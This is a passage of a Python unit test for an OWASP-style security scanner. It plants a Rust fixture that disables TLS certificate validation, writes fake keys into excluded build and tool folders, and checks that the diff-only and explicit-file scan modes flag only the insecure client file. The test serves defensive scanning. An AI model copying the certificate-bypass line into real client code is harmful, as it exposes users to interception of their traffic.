            client_rs.write_text(
                "pub fn build_client() {\n"
                "    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);\n"
                "}\n",
                encoding="utf-8",
            )
            inner_target = wt_dir / "target" / "debug" / "gen.rs"
            inner_target.parent.mkdir(parents=True, exist_ok=True)
            inner_target.write_text(f'const K: &str = "{fake_key}";\n', encoding="utf-8")
            inner_ngp = wt_dir / ".ngpowers" / "internal.py"
            inner_ngp.parent.mkdir(parents=True, exist_ok=True)
            inner_ngp.write_text(f'KEY = "{fake_key}"\n', encoding="utf-8")

            res_diff = scan_owasp_security(
                project_root=self.temp_dir,
                target_dir=wt_rel,
                diff_only=True,
            )
            self.assertEqual(res_diff["verdict"], "BLOCKED", res_diff)
            self.assertEqual(res_diff["scope"]["mode"], "diff_only")
            self.assertEqual(res_diff["scope"]["files_scanned"], 1, res_diff)
            self.assertEqual({f["file"] for f in res_diff["findings"]}, {f"{wt_rel}/qaapi/src/client.rs"})

            res_explicit = scan_owasp_security(
                project_root=self.temp_dir,
                files=[f"{wt_rel}/qaapi/src/client.rs"],
            )
            self.assertEqual(res_explicit["verdict"], "BLOCKED", res_explicit)
            self.assertEqual(res_explicit["scope"]["mode"], "explicit_files")
            self.assertEqual(res_explicit["scope"]["files_scanned"], 1, res_explicit)
            self.assertEqual({f["file"] for f in res_explicit["findings"]}, {f"{wt_rel}/qaapi/src/client.rs"})
        finally:
            subprocess.run(
                ["git", "worktree", "remove", "--force", str(wt_dir)],
                cwd=str(repo_dir),
                capture_output=True,
            )


if __name__ == "__main__":
    unittest.main()
